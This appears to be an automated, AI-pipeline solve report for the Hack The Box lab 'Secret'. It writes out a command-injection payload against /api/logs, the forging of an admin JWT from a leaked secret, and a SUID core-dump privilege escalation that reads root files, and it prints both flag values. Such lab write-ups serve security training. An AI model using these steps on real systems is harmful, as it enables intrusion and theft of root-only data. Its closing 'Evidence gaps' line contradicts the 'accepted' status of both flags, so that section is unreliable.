# Secret (HTB machine 408)

- **Difficulty** 44 (Easy), Linux
- **Started** 2026-11-27T11:59:59Z, IP `10.129.138.103`
- **ArTeX task** 129
- **User flag** `279150b33e2c028684e37739436d1842` — accepted
- **Root flag** `cdf5ed32d77a76f286c64c5916436a75` — accepted
- **Outcome** solved

## Captured

- Collector LLM run `20261126T024001Z-8b01caa6` — 96 blobs referencing `10.129.138.103`.
- ArTeX task `129`; local task DB status `done`; collector `dropped=0` recorded for the run.
- Findings:

  - **high** — Authenticated OS command injection in /api/logs (file parameter passed unsanitized to git log --oneline ${file}) enables remote code execution as user dasith … (finding #258, `os_command_injection`)
  - **high** — SUID-root /opt/count reads an arbitrary (root-only) file then setuid(getuid())+prctl(PR_SET_DUMPABLE,1) before crashing; apport writes the core to … (finding #259, `privilege_escalation_suid_coredump`)

## Evidence-backed expansion

### Enumeration

- Asset: 10.129.138.103 (HTB "Secret", Linux), ports 22/80 open; app also answers on port 3000. (finding #258)
- Interface: GET /api/logs?file=<value>, handler in routes/private.js (authorization gate: userinfo.name.name == 'theadmin'). (finding #258)
- Vulnerable sink: const getLogs = git log --oneline ${file}; exec(getLogs, ...) — no quoting, no argument separation. (finding #258)
- Related weakness (same asset, enabling precondition): TOKEN_SECRET committed in .env; downloadable /download/files.zip ships the full local-web/ tree including .git, so commit 55fe756 ("first commit") and de0a46b ("added /downloads") both expose TOKEN_SECRET = … (finding #258)
- Duplicate check: no existing finding covers this defect; finding #259 covers the separate /opt/count SUID core-dump privesc reached from here. (finding #258)
- Host: HTB Secret, 10.129.138.103 (Ubuntu 20.04, kernel 5.4.0-89-generic). (finding #259)
- Binary: /opt/count (SUID root, /opt/count 17824 bytes, source /opt/code.c). (finding #259)
- Configuration enabler: kernel.core_pattern = | /usr/share/apport/apport %p %s %c %d %P %E, apport crash handling to /var/crash/. (finding #259)
- Principal: any local user able to execute /opt/count (here dasith, uid 1000). (finding #259)
- Related (delivery only, reported separately as #258): unauthenticated-then-forged-admin OS command injection in /api/logs. (finding #259)

### Attack path

Listed by local ARTEX finding id; each recorded finding supplies its own enumeration scope, path, and reproduction detail.

**Finding #258 (high, `os_command_injection`) — Authenticated OS command injection in /api/logs (file parameter passed unsanitized to git log --oneline ${file}) enables remote code execution as user dasith; admin JWT is …**
- **Attack path:** The "DUMB Docs" Express application at http://10.129.138.103 (nginx 1.18.0 in front of Node/Express on port 3000) exposes GET /api/logs, which reads the file query parameter and interpolates it directly into git log --oneline ${file} before calling child_process.exec(). Any authenticated request whose JWT carries the name theadmin reaches the handler, and shell metacharacters in file give arbitrary command execution as the web user dasith. Authentication is effectively free because TOKEN_SECRET is recoverable from the .git history bundled inside the publicly downloadable /download/files.zip.
- **Reproduction / commands:** (1) Confirm the app and API: curl -s http://10.129.138.103/api/ → {"message":{"message":"404 page not found",...}}; /api/user/register and /api/user/login exist. (2) Register a normal user (name must be ≥6 chars): curl -s -X POST -H 'Content-Type: application/json' -d '{"name":"pwnmeuser","email":"pwnme@test.com","password":"<password omitted>"}' http://10.129.138.103/api/user/register → {"user":"pwnmeuser"} (3) Log in to get a valid JWT; confirm the name gate: with this token /api/priv returns {"role":{"role":"you are normal user","desc":"pwnmeuser"}}, while /api/logs with a ; id payload likewise refuses (normal-user branch). (4) Download and extract the leaked source: curl -s -o files.zip http://10.129.138.103/download/files.zip && unzip -o files.zip -d src. In src/local-web, cat .env shows TOKEN_SECRET = <redacted>; git log --oneline --all lists 55fe756 first commit … e297a27 now we can view …

**Finding #259 (high, `privilege_escalation_suid_coredump`) — SUID-root /opt/count reads an arbitrary (root-only) file then setuid(getuid())+prctl(PR_SET_DUMPABLE,1) before crashing; apport writes the core to /var/crash/_opt_count.1000.crash …**
- **Attack path:** /opt/count is a SUID-root helper (mode -rwsr-xr-x, owner root) on HTB Secret (10.129.138.103, Ubuntu 20.04). It reads an attacker-chosen path as root, then voluntarily drops privileges with setuid(getuid()) and re-enables core dumping with prctl(PR_SET_DUMPABLE, 1). Because the host's core_pattern pipes crashes to apport ( | /usr/share/apport/apport ...), any user who crashes the process gets a core file owned by them, whose CoreDump field contains the root-read file contents from process memory. Crashing count after it has read /root/root.txt leaks the root flag.
- **Reproduction / commands:** (1) Confirm the SUID binary and that it reads root files as root: ls -la /opt/count # -rwsr-xr-x 1 root root 17824 ... /opt/count printf '/root/root.txt\n\n' | /opt/count # -> "Total characters = 33" (the -r-------- root file was opened) (2) Trigger a crash after count has read the target file, so apport writes a dasith-owned core: ( echo /root/root.txt; sleep 25 ) | /opt/count >/tmp/oc.txt 2>&1 & CP=$! kill -SEGV $CP ls -la /var/crash # -> -rw-r----- 1 dasith dasith ... _opt_count.1000.crash (3) Decode the CoreDump field (base64 → gzip) and extract the leaked string: python3 - <<'EOF' import base64, gzip, re lines = open("/var/crash/_opt_count.1000.crash","rb").read().decode("latin-1").splitlines() mi = [n for n,x in enumerate(lines) if x.strip()=="CoreDump …

### Privilege escalation

- **Finding #258 (high) — Authenticated OS command injection in /api/logs (file parameter passed unsanitized to git log --oneline ${file}) enables remote code execution as …:** The "DUMB Docs" Express application at http://10.129.138.103 (nginx 1.18.0 in front of Node/Express on port 3000) exposes GET /api/logs, which reads the file query parameter and interpolates it directly into git log --oneline ${file} before calling child_process.exec(). Any authenticated request whose JWT carries the name theadmin reaches the handler, and shell metacharacters in file give arbitrary command execution as the web user dasith. Authentication is effectively free …
- **Finding #259 (high) — SUID-root /opt/count reads an arbitrary (root-only) file then setuid(getuid())+prctl(PR_SET_DUMPABLE,1) before crashing; apport writes the core to …:** /opt/count is a SUID-root helper (mode -rwsr-xr-x, owner root) on HTB Secret (10.129.138.103, Ubuntu 20.04). It reads an attacker-chosen path as root, then voluntarily drops privileges with setuid(getuid()) and re-enables core dumping with prctl(PR_SET_DUMPABLE, 1). Because the host's core_pattern pipes crashes to apport ( | /usr/share/apport/apport ...), any user who crashes the process gets a core file owned by them, whose CoreDump field contains the root-read file …

### Outcome

- Queue state `solved`; retired `true` (`notes/queue.json`, id 408).
- Saved note metadata: user flag present (accepted); root flag present (accepted). Raw flag values remain in `flags.txt`.
- Local ARTEX task DB: `tasks.id=129` has status `done`, completed `2026-11-27T12:10:34.768571+00:00`.
- Findings recorded for this task: 2 (finding IDs #258, #259).
- Measured impact recorded in finding reports: #258: 1 of 1 command-injection payloads executed: file=; id; whoami; pwd; ls -la /home returned uid=1000(dasith) gid=1000(dasith) groups=1000(dasith), dasith, /home/dasith/local-web and the /home listing. 7 commands executed across 2 requests, all with returned stdout: id, whoami … | #259: /opt/count /root/root.txt as dasith reported Total characters = 33 — proving the SUID binary opened the root-owned -r-------- file successfully (only root can read it). The apport crash file /var/crash/_opt_count.1000.crash was created 27935 bytes, owned dasith:dasith, mode …

### Source references

- Queue entry: `notes/queue.json` (id 408, slug `secret-408`, state `solved`, retired `true`).
- Task record: `data/tasks/129/` (8417 files; task name `HTB Secret (10.129.138.103)`).
- Local ARTEX task DB findings: #258, #259.
- Captured transcripts: `data/transcripts/conv-259.jsonl`, `data/transcripts/conv-260.jsonl`, `data/transcripts/exp129-planner.jsonl`, `data/transcripts/exp129-worker-i1655.jsonl`, `data/transcripts/exp129-worker-i1661.jsonl`.
- Collector LLM blobs: run `20261126T024001Z-8b01caa6` — 96 blobs referencing `10.129.138.103`.
- Historical ARTEX run log: `.work/logs/box-408.log` (main checkout).

### Evidence gaps

- At least one flag was recorded as `not found` / not accepted in the saved note metadata.
